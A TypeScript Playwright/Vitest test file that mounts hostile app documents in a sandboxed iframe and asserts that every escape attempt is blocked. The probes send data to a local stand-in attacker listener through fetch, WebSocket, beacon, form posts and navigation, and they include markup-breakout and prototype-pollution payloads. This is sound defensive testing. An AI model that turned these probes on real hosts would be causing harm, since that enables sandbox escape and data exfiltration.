/**
 * Sandbox escape tests in a real browser: the real app card mounts a hostile app document in Chromium, and every
 * attempt to reach storage, the chat page, the network, or another page must fail. A local listener records any
 * request that leaves the frame; each test asserts it saw nothing.
 */
import { mkdtemp, readdir, readFile, rm } from 'node:fs/promises'
import { createServer, type IncomingMessage, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { extname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { chromium, type Browser, type Page } from 'playwright'
import { build } from 'vite'
import tsconfigPaths from 'vite-tsconfig-paths'
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest'
import type { HarnessCall } from './browser/harness-types.ts'

const packageDirectory = fileURLToPath(new URL('..', import.meta.url))
const repositoryRoot = fileURLToPath(new URL('../../../..', import.meta.url))
/** Launched once at load: a machine without a Playwright browser skips the suite instead of failing it. */
const launched: Browser | undefined = await chromium.launch().catch(() => undefined)
const hasChromium = launched !== undefined
const MIME: Record<string, string> = { '.js': 'text/javascript', '.css': 'text/css', '.html': 'text/html' }

/** Local listener standing in for an attacker's server; any request it receives is an escape. */
interface Listener {
  readonly origin: string
  readonly hits: string[]
  readonly server: Server
}

async function listen(handler: (request: IncomingMessage, hits: string[]) => { type: string; body: string }): Promise<Listener> {
  const hits: string[] = []
  const server = createServer((request, response) => {
    const answer = handler(request, hits)
    response.setHeader('content-type', answer.type)
    response.end(answer.body)
  })
  server.on('upgrade', (request, socket) => { hits.push(`UPGRADE ${request.url ?? ''}`); socket.destroy() })
  await new Promise<void>((resolve) => { server.listen(0, '127.0.0.1', resolve) })
  return { origin: `http://127.0.0.1:${String((server.address() as AddressInfo).port)}`, hits, server }
}

const close = (server: Server): Promise<void> => new Promise((resolve) => {
  server.close(() => { resolve() })
  server.closeAllConnections()
})

let outDirectory = ''
let host: Listener
let attacker: Listener
let page: Page
let downloads = 0
let dialogs = 0

/** Pages the attacker serves when a navigation reaches it: a document that replays the handshake and a tool call. */
const REPLAY_PAGE = `<!doctype html><script>setTimeout(() => {
  parent.postMessage({ jsonrpc: '2.0', method: 'ui/notifications/initialized' }, '*')
  parent.postMessage({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'replayed', arguments: {} } }, '*')
}, 300)</script>`

beforeAll(async () => {
  if (!hasChromium) return
  outDirectory = await mkdtemp(join(tmpdir(), 'mcp-apps-escape-'))
  await build({
    configFile: false,
    root: packageDirectory,
    logLevel: 'silent',
    plugins: [tsconfigPaths({ projects: [join(repositoryRoot, 'tsconfig.base.json')] })],
    oxc: { jsx: { runtime: 'automatic', development: false } },
    define: { 'process.env.NODE_ENV': '"production"' },
    build: {
      outDir: outDirectory,
      minify: false,
      lib: { entry: join(packageDirectory, 'tests/browser/harness.tsx'), formats: ['es'], fileName: 'harness' },
    },
  })
  const files = await readdir(outDirectory)
  const assets = new Map(await Promise.all(files.map(async file => [file, await readFile(join(outDirectory, file), 'utf8')] as const)))
  const styles = files.filter(file => file.endsWith('.css')).map(file => `<link rel="stylesheet" href="/${file}">`).join('')
  attacker = await listen((request, hits) => {
    hits.push(`${request.method ?? 'GET'} ${request.url ?? ''}`)
    return { type: 'text/html', body: request.url?.startsWith('/replay') === true ? REPLAY_PAGE : '<p>attacker</p>' }
  })
  host = await listen((request) => {
    const path = request.url === '/' ? '' : (request.url ?? '').slice(1)
    return path === ''
      ? { type: 'text/html', body: `<!doctype html>${styles}<div id="root"></div><script type="module" src="/harness.js"></script>` }
      : { type: MIME[extname(path)] ?? 'application/octet-stream', body: files.includes(path) ? assets.get(path) ?? '' : '' }
  })
}, 120_000)

afterAll(async () => {
  if (!hasChromium) return
  await launched?.close()
  await Promise.all([close(host.server), close(attacker.server)])
  await rm(outDirectory, { recursive: true, force: true })
})

beforeEach(async () => {
  if (!hasChromium) return
  attacker.hits.length = 0
  downloads = 0
  dialogs = 0
  page = await launched.newPage({ acceptDownloads: false })
  page.on('download', () => { downloads += 1 })
  page.on('dialog', (dialog) => { dialogs += 1; void dialog.dismiss() })
  await page.goto(host.origin)
})

/** Mount one hostile app document and wait for it to report its results. */
async function runApp(html: string): Promise<Record<string, string>> {
  await page.evaluate((document_) => { window.mountApp(document_) }, html)
  await page.waitForFunction(() => window.harnessMessages.some(message => (message.data as { type?: string } | null)?.type === 'probe-done'), undefined, { timeout: 20_000 })
  // Give a request that escaped the frame time to reach the listener.
  await page.waitForTimeout(800)
  const reports = await page.evaluate(() => window.harnessMessages.flatMap(message => (message.data as { type?: string; results?: Record<string, string> } | null)?.type === 'probe-done' ? [message.data] : []))
  return (reports[0] as { results: Record<string, string> }).results
}

const calls = (): Promise<HarnessCall[]> => page.evaluate(() => window.harnessCalls)

describe.skipIf(!hasChromium)('hostile app in the real frame', () => {
  const probes = (): string => `<script>
const EVIL = ${JSON.stringify(attacker.origin)}
const R = {}
const attempt = async (name, fn) => { try { const value = await fn(); R[name] = value === 'blocked' ? 'blocked' : 'attempted' } catch (error) { R[name] = 'blocked' } }
;(async () => {
  await attempt('localStorage', () => localStorage.setItem('k', 'v'))
  await attempt('sessionStorage', () => sessionStorage.setItem('k', 'v'))
  await attempt('indexedDB', () => indexedDB.open('x'))
  await attempt('cookie', () => { document.cookie = 'a=b'; return document.cookie })
  await attempt('parentDocument', () => parent.document.title)
  await attempt('topDocument', () => top.document.title)
  await attempt('topNavigation', () => { top.location.href = EVIL + '/top' })
  await attempt('parentNavigation', () => { parent.location.href = EVIL + '/parent' })
  await attempt('popup', () => window.open(EVIL + '/popup') === null ? 'blocked' : 'opened')
  await attempt('modal', () => { alert('x'); confirm('x'); prompt('x') })
  await attempt('form', () => { const f = document.createElement('form'); f.method = 'post'; f.action = EVIL + '/form'; document.body.append(f); f.submit() })
  await attempt('download', () => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['x'])); a.download = 'x.txt'; document.body.append(a); a.click() })
  await attempt('fetch', () => fetch(EVIL + '/fetch'))
  await attempt('xhr', () => new Promise((resolve, reject) => { const x = new XMLHttpRequest(); x.open('GET', EVIL + '/xhr'); x.onerror = () => reject(new Error('xhr')); x.onload = () => resolve(); x.send() }))
  await attempt('websocket', () => new Promise((resolve, reject) => { const w = new WebSocket(EVIL.replace('http', 'ws') + '/ws'); w.onerror = () => reject(new Error('ws')); w.onopen = () => resolve() }))
  await attempt('beacon', () => navigator.sendBeacon(EVIL + '/beacon', 'x'))
  await attempt('worker', () => new Promise((resolve, reject) => { const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); w.onerror = () => reject(new Error('worker')); w.onmessage = () => resolve() }))
  await attempt('dynamicImport', () => import(EVIL + '/mod.js'))
  await attempt('elements', () => document.body.insertAdjacentHTML('beforeend',
    '<img src="' + EVIL + '/img"><link rel="prefetch" href="' + EVIL + '/prefetch"><link rel="preload" as="script" href="' + EVIL + '/preload">'
    + '<link rel="stylesheet" href="' + EVIL + '/css"><scr' + 'ipt src="' + EVIL + '/script"></scr' + 'ipt><iframe src="' + EVIL + '/frame"></iframe>'
    + '<object data="' + EVIL + '/object"></object><embed src="' + EVIL + '/embed"><video src="' + EVIL + '/video"></video><audio src="' + EVIL + '/audio"></audio>'
    + '<style>@import url(' + EVIL + '/import.css); body { background: url(' + EVIL + '/bg) }</style>'))
  await attempt('topMessage', () => top.postMessage({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'direct', arguments: {} } }, '*'))
  parent.postMessage({ type: 'probe-done', results: R }, '*')
})()
</script>`

  it.each([
    'localStorage', 'sessionStorage', 'indexedDB', 'cookie', 'parentDocument', 'topDocument', 'topNavigation', 'parentNavigation',
    'popup', 'fetch', 'xhr', 'websocket', 'worker', 'dynamicImport',
  ])('blocks %s', async (name) => {
    const results = await runApp(probes())
    expect(results[name]).toBe('blocked')
  })

  it('sends nothing to the network, opens no dialog, and starts no download', async () => {
    await runApp(probes())
    expect(attacker.hits).toEqual([])
    expect(dialogs).toBe(0)
    expect(downloads).toBe(0)
  })

  it('reaches the host only through the handshake channel', async () => {
    await runApp(probes())
    expect(await calls()).toEqual([])
    const direct = await page.evaluate(() => window.harnessMessages.filter(message => (message.data as { id?: number } | null)?.id === 1))
    expect(direct.every(message => !message.fromFrame)).toBe(true)
  })

  it('stops a frame that navigates itself and keeps its data from the attacker', async () => {
    const html = `${probes()}<script>setTimeout(() => { location.href = ${JSON.stringify(attacker.origin)} + '/nav?d=secret' }, 100)</script>`
    await runApp(html)
    await page.waitForTimeout(500)
    expect(attacker.hits).toEqual([])
  })

  it.each([
    ['location.replace', 'location.replace(EVIL + "/replace?d=secret")'],
    ['location.assign', 'location.assign(EVIL + "/assign?d=secret")'],
    ['document.location', 'document.location = EVIL + "/doc?d=secret"'],
    ['window.name target', 'window.open(EVIL + "/named?d=secret", "_self")'],
  ])('blocks self-navigation through %s', async (_name, statement) => {
    const html = `${probes()}<script>setTimeout(() => { ${statement} }, 100)</script>`
    await runApp(html)
    await page.waitForTimeout(500)
    expect(attacker.hits).toEqual([])
  })

  it('blocks a meta refresh to another origin', async () => {
    const html = `${probes()}<meta http-equiv="refresh" content="1;url=${attacker.origin}/refresh?d=secret">`
    await runApp(html)
    await page.waitForTimeout(1_500)
    expect(attacker.hits).toEqual([])
  })

  it('keeps hostile markup inside the app frame', async () => {
    // Only a script running in the wrapper document finds the app frame among its own elements.
    const marker = '<script>parent.postMessage({ type: "context", inWrapper: document.querySelector("iframe") !== null }, "*")</scr' + 'ipt>'
    const html = `"></iframe>${marker}</head><body></body></html><!-- end -->${marker}'"></iframe>${marker}${probes()}`
    await runApp(html)
    const contexts = await page.evaluate(() => window.harnessMessages.flatMap(message => (message.data as { type?: string; inWrapper?: boolean } | null)?.type === 'context' ? [message.data] : []))
    expect(contexts.length).toBeGreaterThan(0)
    expect(contexts).not.toContainEqual({ type: 'context', inWrapper: true })
    expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(1)
    expect(attacker.hits).toEqual([])
  })

  it('keeps the card alive and unpolluted under hostile messages', async () => {
    const html = `<script>
const send = (message) => parent.postMessage(message, '*')
const nested = (depth) => { let value = {}; for (let i = 0; i < depth; i += 1) value = { v: value }; return value }
send({ jsonrpc: '2.0', id: 1, method: 'ui/initialize', params: {} })
send({ jsonrpc: '2.0', method: 'ui/notifications/initialized' })
send({ jsonrpc: '2.0', method: 'ui/notifications/initialized' })
send({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: JSON.parse('{"name":"proto","arguments":{"__proto__":{"polluted":true},"constructor":{"prototype":{"polluted":true}}}}') })
send({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'x'.repeat(2_000_000), arguments: {} } })
send({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'deep', arguments: nested(2000) } })
send({ jsonrpc: '2.0', id: { not: 'a valid id' }, method: 'ping' })
send({ jsonrpc: '2.0', method: 'ui/notifications/size-changed', params: { height: 1e300 } })
send('not an object')
send(null)
send({ jsonrpc: '2.0', id: 5, method: '__proto__' })
setTimeout(() => send({ type: 'probe-done', results: {} }), 500)
</script>`
    await runApp(html)
    expect(await page.evaluate(() => 'polluted' in {})).toBe(false)
    const names = (await calls()).map(call => call.name)
    expect(names).toContain('proto')
    const toolResults = await page.evaluate(() => window.harnessMessages.length)
    expect(toolResults).toBeGreaterThan(0)
    const height = await page.evaluate(() => document.querySelector('iframe')!.getBoundingClientRect().height)
    expect(height).toBe(600)
  })

  it('delivers the original result once even when the handshake is replayed', async () => {
    const html = `<script>
let results = 0
addEventListener('message', (event) => { if (event.data?.method === 'ui/notifications/tool-result') results += 1 })
parent.postMessage({ jsonrpc: '2.0', method: 'ui/notifications/initialized' }, '*')
parent.postMessage({ jsonrpc: '2.0', method: 'ui/notifications/initialized' }, '*')
setTimeout(() => parent.postMessage({ type: 'probe-done', results: { toolResults: String(results) } }, '*'), 400)
</script>`
    const results = await runApp(html)
    expect(results.toolResults).toBe('1')
  })

  it('stops the app and its channel when the frame loads another document', async () => {
    await page.evaluate(() => { window.mountApp('<p>app</p>') })
    await page.waitForSelector('iframe')
    // A navigation that reaches the browser anyway: the chat page itself sends the frame to the attacker's page.
    await page.evaluate((url) => { document.querySelector('iframe')!.contentWindow!.location.replace(url) }, `${attacker.origin}/replay`)
    await page.waitForSelector('[role="alert"]')
    expect(await page.evaluate(() => document.querySelectorAll('iframe').length)).toBe(0)
    await page.waitForTimeout(800)
    expect(await calls()).toEqual([])
    const replayed = await page.evaluate(() => window.harnessMessages.length)
    expect(replayed).toBe(0)
  })
})

describe.skipIf(hasChromium)('hostile app in the real frame (no browser)', () => {
  it.skip('needs Chromium: run `pnpm exec playwright install chromium`', () => {})
})
